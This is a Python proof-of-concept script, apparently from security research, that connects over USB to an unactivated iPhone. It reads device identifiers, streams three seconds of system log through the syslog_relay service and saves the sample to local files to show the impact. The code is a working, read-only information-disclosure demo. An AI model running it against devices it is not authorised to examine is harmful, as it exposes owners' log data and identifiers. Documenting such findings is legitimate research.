"""PoC #02 impact demo: stream syslog from the Unactivated iPhone via
com.apple.syslog_relay (AllowUnactivatedService=true) for 3 seconds.
Saves analysis/poc02_syslog_sample.txt. Read-only."""
import asyncio
import json
import struct
import time

from pymobiledevice3.lockdown import create_using_usbmux

OUT = r"analysis\poc02_syslog_sample.txt"
META = r"analysis\poc02_syslog.json"
SECONDS = 3.0


async def main():
    ld = await create_using_usbmux()
    values = ld.all_values
    info = {
        "ProductVersion": values.get("ProductVersion"),
        "BuildVersion": values.get("BuildVersion"),
        "ActivationState": values.get("ActivationState"),
        "BrickState": values.get("BrickState"),
        "DeviceClass": values.get("DeviceClass"),
        "UniqueDeviceID": values.get("UniqueDeviceID"),
    }
    print("device:", json.dumps(info))

    conn = await ld.start_lockdown_service("com.apple.syslog_relay")
    print("service started: com.apple.syslog_relay")

    chunks = []
    deadline = time.monotonic() + SECONDS
    while time.monotonic() < deadline:
        remaining = deadline - time.monotonic()
        if remaining <= 0:
            break
        try:
            data = await asyncio.wait_for(conn.recv_any(4096), timeout=remaining)
        except asyncio.TimeoutError:
            break
        if not data:
            break
        chunks.append(data)
    await conn.close()

    raw = b"".join(chunks)
    print("captured %d bytes in %.1fs" % (len(raw), SECONDS))

    # syslog_relay framing: 4-byte big-endian length + payload per message
    msgs = []
    off = 0
    framed = True
    while off + 4 <= len(raw):
        ln = struct.unpack(">I", raw[off:off + 4])[0]
        if ln == 0 or ln > 1 << 20 or off + 4 + ln > len(raw):
            framed = False
            break
        msgs.append(raw[off + 4:off + 4 + ln])
        off += 4 + ln

    lines = []
    if framed and msgs:
        for m in msgs:
            lines.append(m.rstrip(b"\x00").decode("utf-8", "replace"))
    else:
        # not length-framed: treat as stream of lines
        for part in raw.split(b"\x00"):
            part = part.strip()
            if part:
                lines.append(part.decode("utf-8", "replace"))

    with open(OUT, "w", encoding="utf-8") as f:
        f.write("PoC #02 syslog impact demo - com.apple.syslog_relay on Unactivated device\n")
        f.write("device: %s\n" % json.dumps(info))
        f.write("captured: %d bytes in %.1fs, framed=%s, messages=%d\n\n"
                % (len(raw), SECONDS, framed, len(lines)))
        for ln in lines:
            f.write(ln + "\n")
        if not lines:
            f.write("[raw hex]\n")
            for i in range(0, min(len(raw), 512), 32):
                f.write(raw[i:i + 32].hex() + "\n")

    with open(META, "w", encoding="utf-8") as f:
        json.dump({"device": info, "bytes": len(raw), "framed": framed,
                   "messages": len(lines), "seconds": SECONDS}, f, indent=2)

    print("messages: %d (framed=%s) -> %s" % (len(lines), framed, OUT))
    for ln in lines[:12]:
        print("  |", ln[:160])


if __name__ == "__main__":
    asyncio.run(main())
